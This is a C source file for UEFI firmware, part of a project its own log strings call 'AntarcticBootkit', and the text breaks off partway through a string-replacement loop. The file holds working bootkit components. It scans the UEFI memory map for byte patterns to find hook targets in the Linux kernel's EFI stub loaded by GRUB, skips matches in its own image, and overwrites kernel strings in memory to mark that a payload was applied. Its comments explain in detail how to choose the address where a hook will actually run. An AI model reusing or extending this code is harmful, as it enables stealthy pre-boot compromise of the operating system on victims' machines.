// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Utils Pattern
**/



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/BaseMemoryLib.h
// Provides copy memory, fill memory, zero memory, and GUID functions. The Base Memory Library provides optimized implementations for common memory-based operations. These functions should be used in place of coding your own loops to do equivalent common functions. This allows optimized library implementations to help increase performance.
#include <Library/BaseMemoryLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/MemoryAllocationLib.h
// Provides services to allocate and free memory buffers of various memory types and alignments. The Memory Allocation Library abstracts various common memory allocation operations. This library allows code to be written in a phase-independent manner because the allocation of memory in PEI, DXE, and SMM (for example) is done via a different mechanism. Using a common library interface makes it much easier to port algorithms from phase to phase.
#include <Library/MemoryAllocationLib.h>



// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------
// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/LoadedImage.h
// UEFI 2.0 Loaded image protocol definition. Every EFI driver and application is passed an image handle when it is loaded. This image handle will contain a Loaded Image Protocol.
#include <Protocol/LoadedImage.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------



/**
	@brief          Searches for a specified pattern in a memory region.
	@details        This function searches for the specified pattern (byte sequence) in the memory region defined. It compares the memory content against the provided pattern, which can contain wildcard bytes to represent don't care values. If the pattern is found within the specified memory region, the pointer is updated with the address of the FIRST OCCURRENCE.


	@param[in]      Pattern                     The pattern to search for.
	@param[in]      Wildcard                    The wildcard value used in the pattern.
	@param[in]      PatternLength               The length of the pattern to search for.
	@param[in]      Base                        The base address of the memory region to search within.
	@param[in]      Size                        The size of the memory region to search within.
	@param[out]     Found                       On return, points to the address of the first occurrence of the pattern if found.


	@retval         EFI_SUCCESS                 The pattern was found, and Found is updated with the address of the first occurrence.
	@retval         EFI_NOT_FOUND               The pattern was not found within the specified memory region.
	@retval         EFI_INVALID_PARAMETER       One or more input parameters are invalid.
**/
EFI_STATUS
Boot_UtilsPattern_FindPattern(
	IN              CONST UINT8*                Pattern,
	IN              UINT8                       Wildcard,
	IN              UINT32                      PatternLength,
	IN              CONST VOID*                 Base,
	IN              UINT32                      Size,
	OUT             VOID                        **Found
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Check if essential parameters are NULL
	//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Check if essential parameters are NULL\r\n");

	// Failed
	if (Found == NULL || Pattern == NULL || Base == NULL)
	{
		//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Check [Check if essential parameters are NULL].\r\n");
		return EFI_INVALID_PARAMETER;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	*Found = NULL;


	// ---------------------------------------------------------------------------------------------------------------------
	// Iterate through memory searching pattern
	//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Iterate through memory searching pattern\r\n");

	// Loop
	for (UINT8 *Address = (UINT8*)Base; Address < (UINT8*)((UINTN)Base + Size - PatternLength); ++Address)
	{
		UINT32 i;
		/*
		for (i = 0; i < PatternLength; ++i)
		{
			if (Pattern[i] != Wildcard && (*(Address + i) != Pattern[i]))
				break;
		}
		*/
		for (i = 0; i < PatternLength; ++i)
		{
			// Only compare if this pattern byte is not the wildcard
			if (Pattern[i] != Wildcard)
			{
				if (Address[i] != Pattern[i])
				{
					break; // mismatch, stop checking this address
				}
			}
		}

		// Match found
		if (i == PatternLength)
		{
			//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Match found\r\n");

			// Set found pointer to matching address
			//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Set found pointer to matching address\r\n");

			*Found = (VOID*)Address;
			return EFI_SUCCESS;
		}
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Match not found
	//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Match not found.\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	//PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPattern) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return EFI_NOT_FOUND;
}



/**
	@brief          Converts a UEFI memory type value to its human-readable wide string representation.
	@details        This helper function maps a numeric EFI_MEMORY_TYPE value to its corresponding constant name as a wide-character string literal. It is intended for diagnostic and debug print output where a human-readable description of a memory descriptor type is needed. If the provided type does not match any known EFI_MEMORY_TYPE value, the string "Unknown" is returned.


	@param[in]      Type                        The numeric UEFI memory type value to convert, as defined by EFI_MEMORY_TYPE.


	@return                                     A pointer to a null-terminated wide-character string literal representing the memory type name, or L"Unknown" if the type is not recognized.
**/
CONST CHAR16*
FunctionLocal_UtilsPattern_MemoryTypeToStr(
	IN              UINT32                      Type
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Map numeric memory type to its wide-character string representation

	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#memory-type-usage-before-exitbootservices
	switch (Type)
	{
		// Reserved memory region, not usable
		case EfiReservedMemoryType:
			return L"EfiReservedMemoryType";

		// Memory region containing loader code
		case EfiLoaderCode:
			return L"EfiLoaderCode";

		// Memory region containing loader data
		case EfiLoaderData:
			return L"EfiLoaderData";

		// Memory region containing UEFI Boot Services code
		case EfiBootServicesCode:
			return L"EfiBootServicesCode";

		// Memory region containing UEFI Boot Services data
		case EfiBootServicesData:
			return L"EfiBootServicesData";

		// Memory region containing UEFI Runtime Services code
		case EfiRuntimeServicesCode:
			return L"EfiRuntimeServicesCode";

		// Memory region containing UEFI Runtime Services data
		case EfiRuntimeServicesData:
			return L"EfiRuntimeServicesData";

		// Conventional RAM region available for general use
		case EfiConventionalMemory:
			return L"EfiConventionalMemory";

		// Memory region marked as unusable due to errors
		case EfiUnusableMemory:
			return L"EfiUnusableMemory";

		// ACPI reclaimable memory
		case EfiACPIReclaimMemory:
			return L"EfiACPIReclaimMemory";

		// ACPI NVS (Non-Volatile Storage) memory
		case EfiACPIMemoryNVS:
			return L"EfiACPIMemoryNVS";

		// Memory-mapped I/O region
		case EfiMemoryMappedIO:
			return L"EfiMemoryMappedIO";

		// Memory-mapped I/O port space region
		case EfiMemoryMappedIOPortSpace:
			return L"EfiMemoryMappedIOPortSpace";

		// PAL (Processor Abstraction Layer) code region
		case EfiPalCode:
			return L"EfiPalCode";

		// Unrecognized memory type
		default:
			return L"Unknown";
	}
}



/**
	@brief          Searches the entire UEFI memory map for all occurrences of a specified byte pattern, returning the first valid match found outside the bounds of the currently loaded image.
	@details        This function retrieves the current UEFI memory map and iterates through every descriptor entry in physical address ascending order (as returned by the firmware), restricting the scan to memory regions that are likely to contain executable code or loaded images: EfiConventionalMemory, EfiLoaderCode, EfiLoaderData, EfiBootServicesCode, EfiBootServicesData, EfiACPIReclaimMemory, and EfiACPIMemoryNVS. For each eligible region, a sliding scan window repeatedly calls Boot_UtilsPattern_FindPattern() to locate every occurrence of the pattern within that region. Matches that fall within the bounds of the currently executing image are automatically discarded to prevent self-referential results. The UEFI firmware returns the memory map descriptors sorted in ascending physical address order. When GRUB calls gBS->LoadImage() to load the vmlinuz image, the firmware allocates memory for the PE image and places it at the lowest available EfiLoaderCode region, that is, the first EfiLoaderCode descriptor in ascending address order. This is the region from which the vmlinuz EFI stub will actually execute. The PE entry point, and all functions inside the stub, live at addresses within this region. In practice, multiple copies of the same byte pattern are found in memory at the time the GrubEfiStartImage hook fires: 1 - A copy in the first EfiLoaderCode region (~15MB at a low address) -> This is the vmlinuz image as loaded by GRUB via LoadImage. Execution flows through this region. Hooks installed here will be reached when the stub executes. 2 - A copy in a larger EfiLoaderCode region (32MB at a higher address, e.g. 0xBE000000) -> This appears to be a separate mapping or staging area of the same vmlinuz binary. Execution does NOT flow through this region in the normal boot path. Hooks installed here will never fire because the vmlinuz stub never executes from this address range. 3 - Copies in EfiLoaderData regions -> These are data copies or runtime relocation artifacts. Not executable, never reached. 4 - Copies in EfiBootServicesData -> These are incidental copies in firmware data structures. Not executable, never reached. A previous version of this function attempted to prioritize matches in EfiLoaderCode regions larger than 16MB as "probable kernel candidates". This heuristic was incorrect because it caused the function to skip the first (correct) region and return an address in the larger staging region where the hook silently does nothing. The correct behavior is to return the first match in ascending physical address order, which is always the one in the executable region where the vmlinuz stub actually runs. All matches found during the scan are printed to the console for diagnostic purposes, clearly labeled as stored (for the first valid match) or ignored (for subsequent ones). A hexdump of 40 bytes before and after each match is also printed for immediate visual inspection of the surrounding context. The output parameter Found receives the address of the first valid match found outside the bounds of the currently loaded image, in physical address ascending order.


	@param[in]      Pattern                     Pointer to the byte pattern to search for. Wildcard positions in the pattern are matched against any byte value.
	@param[in]      Wildcard                    The byte value used within Pattern to indicate a position that matches any byte in the target memory.
	@param[in]      PatternLength               The length in bytes of the Pattern buffer.
	@param[out]     Found                       On success, receives a pointer to the address of the first valid match found outside the bounds of the currently loaded image, in physical address ascending order.


	@retval         EFI_SUCCESS                 At least one valid match was found. Found is updated with the address of the first occurrence.
	@retval         EFI_NOT_FOUND               The pattern was not found in any eligible memory region after filtering self-image matches.
	@retval         EFI_INVALID_PARAMETER       Found is NULL, Pattern is NULL, or PatternLength is zero.
	@retval         EFI_OUT_OF_RESOURCES        Memory allocation for the memory map buffer failed.
	@retval         Other                       An unexpected error code returned by gBS->GetMemoryMap() during the initial size query or the actual retrieval call.
**/
EFI_STATUS
Boot_UtilsPattern_FindPatternInMemoryMap(
	IN              CONST UINT8                 *Pattern,
	IN              UINT8                       Wildcard,
	IN              UINT32                      PatternLength,
	OUT             VOID                        **Found
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Variables

	// Return status of UEFI service calls
	EFI_STATUS Status;

	// Size in bytes of the memory map buffer
	UINTN MapSize = 0;

	// Pointer to the allocated memory map buffer
	EFI_MEMORY_DESCRIPTOR *MemoryMap = NULL;

	// Pointer to the current memory map descriptor entry
	EFI_MEMORY_DESCRIPTOR *Desc;

	// Current memory map key (required by GetMemoryMap)
	UINTN MapKey;

	// Size in bytes of a single EFI_MEMORY_DESCRIPTOR
	UINTN DescriptorSize;

	// Version of the EFI_MEMORY_DESCRIPTOR structure
	UINT32 DescriptorVersion;

	// Total number of entries in the memory map
	UINTN EntryCount;

	// Temporary pointer to hold each individual match result from Boot_UtilsPattern_FindPattern
	VOID *localFound = NULL;

	// Tracks whether the first valid external match has already been stored in *Found
	// Once TRUE, subsequent matches are still printed for diagnostics but do not overwrite *Found
	BOOLEAN FoundAny = FALSE;

	// Self-image info (used to skip matches inside our own loaded image)

	// Base address of our own loaded EFI image
	VOID *SelfImageBase = NULL;
	// Size in bytes of our own loaded EFI image
	UINTN SelfImageSize = 0;
	// Whether self-image base and size were successfully retrieved
	BOOLEAN HaveSelfImage = FALSE;


	// ---------------------------------------------------------------------------------------------------------------------
	// Validate input parameters before proceeding

	// Reject NULL output pointer, NULL pattern, or zero-length pattern
	if (Found == NULL || Pattern == NULL || PatternLength == 0)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Invalid parameters.\n");
		return EFI_INVALID_PARAMETER;
	}

	// Initialize the output pointer to NULL before any search
	*Found = NULL;


	// ---------------------------------------------------------------------------------------------------------------------
	// Retrieve base address and size of our own loaded image to exclude self-matches
	// This prevents the scan from returning a match that points into our own bootkit binary,
	// which would cause us to overwrite our own code when installing a hook

	// Only attempt if the global image handle is available
	if (gImageHandle != NULL)
	{
		EFI_LOADED_IMAGE_PROTOCOL *SelfLI = NULL;

		// Query the EFI_LOADED_IMAGE_PROTOCOL on our own image handle
		// https://uefi.org/specs/UEFI/2.11/11_Protocols_Driver_Model.html#efi-loaded-image-protocol
		Status = gBS->HandleProtocol(gImageHandle, &gEfiLoadedImageProtocolGuid, (VOID**)&SelfLI);

		// If protocol was retrieved successfully, extract base and size
		if (!EFI_ERROR(Status) && SelfLI != NULL)
		{
			// Virtual base address where our image is loaded in memory
			SelfImageBase = SelfLI->ImageBase;
			// Total byte size of our loaded image in memory
			SelfImageSize = SelfLI->ImageSize;
			if (SelfImageBase != NULL && SelfImageSize != 0)
			{
				// Mark self-image info as valid for use in the match filtering loop below
				HaveSelfImage = TRUE;
				PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Self image: Base=%p Size=0x%lx\n", SelfImageBase, (UINT64)SelfImageSize);
			}
		}
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// First call to GetMemoryMap with a NULL buffer to query the required buffer size
	// This call is expected to fail with EFI_BUFFER_TOO_SMALL - that is the intended behavior

	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-getmemorymap
	Status = gBS->GetMemoryMap(&MapSize, MemoryMap, &MapKey, &DescriptorSize, &DescriptorVersion);

	// EFI_BUFFER_TOO_SMALL is expected here since we passed a NULL buffer
	// Any other error code means the call failed for an unexpected reason
	if (Status != EFI_BUFFER_TOO_SMALL && EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - GetMemoryMap (initial) failed: %r\n", Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Add extra space to the required size to absorb potential growth between the two GetMemoryMap calls
	// AllocatePool itself may add new descriptors to the memory map, so we pad to avoid a second EFI_BUFFER_TOO_SMALL
	MapSize += DescriptorSize * 32;


	// ---------------------------------------------------------------------------------------------------------------------
	// Allocate pool memory to hold the full memory map

	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-allocatepool
	MemoryMap = AllocatePool(MapSize);

	// Allocation failed
	if (MemoryMap == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - AllocatePool for MemoryMap failed\n");
		return EFI_OUT_OF_RESOURCES;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Second call to GetMemoryMap to actually fill the allocated buffer with the current memory map
	// The firmware fills the buffer with descriptors sorted in ascending physical address order

	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-getmemorymap
	Status = gBS->GetMemoryMap(&MapSize, MemoryMap, &MapKey, &DescriptorSize, &DescriptorVersion);

	// Failed to retrieve the memory map
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - GetMemoryMap (real) failed: %r\n", Status);

		// Free the previously allocated buffer before returning
		// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-freepool
		FreePool(MemoryMap);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Calculate the total number of descriptor entries in the memory map
	// Descriptors are iterated in physical address ascending order as returned by the firmware
	EntryCount = MapSize / DescriptorSize;
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - MemoryMap entries = %u, DescriptorSize = %u\n", (UINT32)EntryCount, (UINT32)DescriptorSize);


	// ---------------------------------------------------------------------------------------------------------------------
	// Iterate through every descriptor entry in physical address ascending order
	for (UINTN i = 0; i < EntryCount; ++i)
	{

		// -----------------------------------------------------------------------------------------------------------------
		// Compute the address of the current descriptor by stepping through the buffer
		// by DescriptorSize (which may be larger than sizeof(EFI_MEMORY_DESCRIPTOR))
		Desc = (EFI_MEMORY_DESCRIPTOR *)((UINT8 *)MemoryMap + (i * DescriptorSize));


		// -----------------------------------------------------------------------------------------------------------------
		// Filter memory types: only scan regions that are likely to contain loaded code or data
		// Skipping reserved, MMIO, and runtime regions avoids scanning memory that cannot contain PE images

		// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#memory-type-usage-before-exitbootservices
		switch (Desc->Type)
		{
			// General-purpose RAM available for use
			case EfiConventionalMemory:

			// Code loaded by the boot loader
			// IMPORTANT: when GRUB calls gBS->LoadImage() for vmlinuz, the firmware places the
			// PE image at the FIRST available EfiLoaderCode region in ascending address order.
			// This is where the vmlinuz EFI stub executes from. There may be additional
			// EfiLoaderCode regions at higher addresses containing copies of the same binary,
			// but execution never flows through those copies. The correct hook target is always
			// in the first EfiLoaderCode region encountered in ascending address order.
			case EfiLoaderCode:

			// Data associated with the boot loader (relocations, variables, copies)
			case EfiLoaderData:

			// UEFI Boot Services driver code
			case EfiBootServicesCode:

			// UEFI Boot Services driver data
			case EfiBootServicesData:

			// ACPI tables, reclaimable after ExitBootServices
			case EfiACPIReclaimMemory:

			// ACPI firmware NVS memory, must be preserved across S3 resume
			case EfiACPIMemoryNVS:
				// These types pass the filter and will be scanned
				break;

			default:
				// Skip reserved, MMIO, runtime services, and all other region types
				continue;
		}


		// -----------------------------------------------------------------------------------------------------------------
		// Extract the physical start address of this memory region
		EFI_PHYSICAL_ADDRESS PhysStart = Desc->PhysicalStart;

		// Compute the total byte size of this region (NumberOfPages * 4096 bytes per page)
		UINTN RegionSize = Desc->NumberOfPages * EFI_PAGE_SIZE;

		// Skip regions that are too small to contain the full pattern
		if (RegionSize < PatternLength) continue;

		// Log every region that passes the filter so the full scan is visible in the debug output
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Desc=%u Type=%s Start=0x%p Size=0x%lx Pages=%lu\n", (UINT32)i, FunctionLocal_UtilsPattern_MemoryTypeToStr((UINT32)Desc->Type), (VOID*)(UINTN)PhysStart, (UINT64)RegionSize, (UINT64)Desc->NumberOfPages);


		// -----------------------------------------------------------------------------------------------------------------
		// Clamp the region size to UINT32 max since Boot_UtilsPattern_FindPattern uses UINT32 for its Size parameter
		UINT32 ScanSize32 = (RegionSize > 0xFFFFFFFFUL) ? 0xFFFFFFFFUL : (UINT32)RegionSize;

		// Cast the physical address to a byte pointer for the scan loop
		UINT8 *RegionPtr = (UINT8*)(UINTN)PhysStart;


		// -----------------------------------------------------------------------------------------------------------------
		// Initialize the sliding scan window at the start of the region
		// Advancing by 1 byte after each match ensures overlapping patterns are not missed

		// Current scan position within the region
		UINT8 *scanPtr = RegionPtr;
		// Number of bytes left to scan in this region
		UINT32 remaining = ScanSize32;


		// -----------------------------------------------------------------------------------------------------------------
		// Scan loop: keep searching until not enough bytes remain to hold the full pattern
		while (remaining >= PatternLength)
		{
			// Search for the pattern starting at scanPtr within the remaining bytes of this region
			Status = Boot_UtilsPattern_FindPattern(Pattern, Wildcard, PatternLength, scanPtr, remaining, &localFound);

			// No more matches in the remaining portion of this region - move to the next descriptor
			if (EFI_ERROR(Status) || localFound == NULL)
			{
				break;
			}

			// Compute the absolute address of the match and its byte offset from the region start
			UINTN foundAddr      = (UINTN)localFound;
			UINTN offsetInRegion = foundAddr - (UINTN)RegionPtr;


			// -------------------------------------------------------------------------------------------------------------
			// Discard matches that fall within our own loaded image
			// Returning such a match would cause us to overwrite our own code when installing a hook
			if (HaveSelfImage)
			{
				UINTN selfStart = (UINTN)SelfImageBase;
				UINTN selfEnd   = selfStart + SelfImageSize;

				if (foundAddr >= selfStart && foundAddr < selfEnd)
				{
					PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Ignored match inside our own image at %p\n", localFound);

					// Advance the scan pointer by one byte past this match and recalculate remaining
					scanPtr   = (UINT8*)localFound + 1;
					remaining = (UINT32)((RegionPtr + ScanSize32) - scanPtr);
					continue;
				}
			}


			// -------------------------------------------------------------------------------------------------------------
			// Valid external match found
			// Classify it as STORED (first occurrence) or ignored (subsequent occurrence)

			if (!FoundAny)
			{
				// First valid external match - store it in the output parameter
				// This is the match that will be returned to the caller
				// It corresponds to the first occurrence in ascending physical address order,
				// which is always the correct hook installation target (see @details)
				*Found   = localFound;
				FoundAny = TRUE;

				PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Match stored: Desc=%u Type=%s Start=0x%p Size=0x%lx Match=0x%p Offset=0x%lx\n", (UINT32)i, FunctionLocal_UtilsPattern_MemoryTypeToStr((UINT32)Desc->Type), (VOID*)(UINTN)PhysStart, (UINT64)RegionSize, localFound, (UINT64)offsetInRegion);
			}
			else
			{
				// Subsequent match - already have the correct result stored
				// Log this occurrence for diagnostic purposes only, do not overwrite *Found
				// These are typically copies of the same binary at higher addresses that are
				// never executed directly and would be wrong hook installation targets
				PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Match ignored: Desc=%u Type=%s Start=0x%p Size=0x%lx Match=0x%p Offset=0x%lx\n", (UINT32)i, FunctionLocal_UtilsPattern_MemoryTypeToStr((UINT32)Desc->Type), (VOID*)(UINTN)PhysStart, (UINT64)RegionSize, localFound, (UINT64)offsetInRegion);
			}


			// -------------------------------------------------------------------------------------------------------------
			// Hexdump 40 bytes before and after the match, clamped to region boundaries
			// Printed for every match regardless of whether it was stored or ignored

			// Start of the current memory region
			UINTN regionStart = (UINTN)RegionPtr;
			// End of the current memory region
			UINTN regionEnd   = regionStart + ScanSize32;
			// Absolute address of the pattern match
			UINTN matchStart  = (UINTN)localFound;
			// Address just past the last byte of the match
			UINTN matchEnd    = matchStart + PatternLength;

			// Start dumping 40 bytes before the match, but never before the region start
			UINTN dumpStart = (matchStart > 40) ? matchStart - 40 : regionStart;
			if (dumpStart < regionStart) dumpStart = regionStart;

			// Stop dumping 40 bytes after the match end, but never past the region end
			UINTN dumpEnd = matchEnd + 40;
			if (dumpEnd > regionEnd) dumpEnd = regionEnd;

			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Hexdump %p .. %p (match at %p)\n", (VOID*)dumpStart, (VOID*)dumpEnd, localFound);

			// Print each byte as two hex digits, inserting a newline every 16 bytes
			for (UINTN p = dumpStart; p < dumpEnd; ++p)
			{
				PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"%02x ", *((UINT8*)p));
				if (((p - dumpStart + 1) % 16) == 0) PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"\n");
			}
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"\n");


			// -------------------------------------------------------------------------------------------------------------
			// Advance the scan pointer by one byte past the current match to continue searching
			// Advancing by 1 instead of PatternLength ensures overlapping patterns are not missed
			scanPtr   = (UINT8*)localFound + 1;
			remaining = (UINT32)((RegionPtr + ScanSize32) - scanPtr);
		}
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Release the memory map buffer now that scanning is complete

	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-freepool
	FreePool(MemoryMap);


	// ---------------------------------------------------------------------------------------------------------------------
	// Return based on whether any valid external match was found

	// At least one valid external match was found and stored in *Found
	if (FoundAny)
	{
		return EFI_SUCCESS;
	}

	// No valid external match was found in any scanned region
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (FindPatternInMemoryMap) - Pattern not found in any scanned region\n");
	return EFI_NOT_FOUND;
}



/**
	@brief          Replaces all occurrences of a string within a memory buffer with a replacement string of equal length.
	@details        This function scans the provided memory buffer for all occurrences of SearchString and overwrites each match in-place with ReplaceString. Because the operation is performed directly on the mapped memory region, both strings must have identical lengths, this avoids any byte displacement or corruption of the surrounding data layout, making the function safe for use on firmware-mapped images. A typical use case is branding a modified kernel image, for example replacing every occurrence of "Linux version" with a custom string (e.g. "$TMG = GOAT$7") to leave a recognisable signature that confirms the bootkit's payload has been applied correctly. Scanning advances one byte past the start of each match so that overlapping occurrences are not missed.


	@param[in]      Buffer                      The base address of the memory region to scan.
	@param[in]      Size                        The size of the memory region to scan, in bytes.
	@param[in]      SearchString                The ASCII string to search for.
	@param[in]      ReplaceString               The ASCII string to write in place of each match. Must be the same length as SearchString.


	@retval         UINTN                       The number of occurrences successfully replaced.
	@retval         0                           No occurrences were found, or one or more input parameters are invalid.
**/
UINTN
Boot_UtilsPattern_ReplaceAllOccurrencesOfString(
	IN              UINT8                       *Buffer,
	IN              UINT64                      Size,
	IN              CHAR8                       *SearchString,
	IN              CHAR8                       *ReplaceString
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Check if essential parameters are NULL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Check if essential parameters are NULL\r\n");

	// Failed
	if (Buffer == NULL || SearchString == NULL || ReplaceString == NULL || Size == 0)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Check [Check if essential parameters are NULL].\r\n");
		return 0;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	UINT32 SearchLength = (UINT32)AsciiStrLen(SearchString);
	UINT32 ReplaceLength = (UINT32)AsciiStrLen(ReplaceString);
	UINTN PatchCount = 0;
	UINT8 *SearchBase = Buffer;
	UINT64 Remaining = Size;


	// ---------------------------------------------------------------------------------------------------------------------
	// Check that both strings have equal length to ensure safe in-place replacement
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Check that both strings have equal length to ensure safe in-place replacement\r\n");

	// Failed
	if (SearchLength != ReplaceLength || SearchLength == 0)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Check [Check that both strings have equal length to ensure safe in-place replacement].\r\n");
		return 0;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Scan buffer for all occurrences of SearchString and replace each one with ReplaceString
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - Scan buffer for all occurrences of SearchString and replace each one with ReplaceString\r\n");

	// Loop
	while (Remaining >= SearchLength)
	{
		// Search for next occurrence
		VOID *Found = NULL;
		EFI_STATUS Status = Boot_UtilsPattern_FindPattern((UINT8*)SearchString, 0xCC, SearchLength, SearchBase, (UINT32)Remaining, &Found);

		// No more occurrences
		if (EFI_ERROR(Status) || Found == NULL)
		{
			PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Utils/Pattern.c] (ReplaceAllOccurrencesOfString) - No more occurrences found\r\n");
			break;
		}

		// Overwrite the match in-place with ReplaceString
		CopyMem(Found, ReplaceString, ReplaceLength);
		PatchCount++;

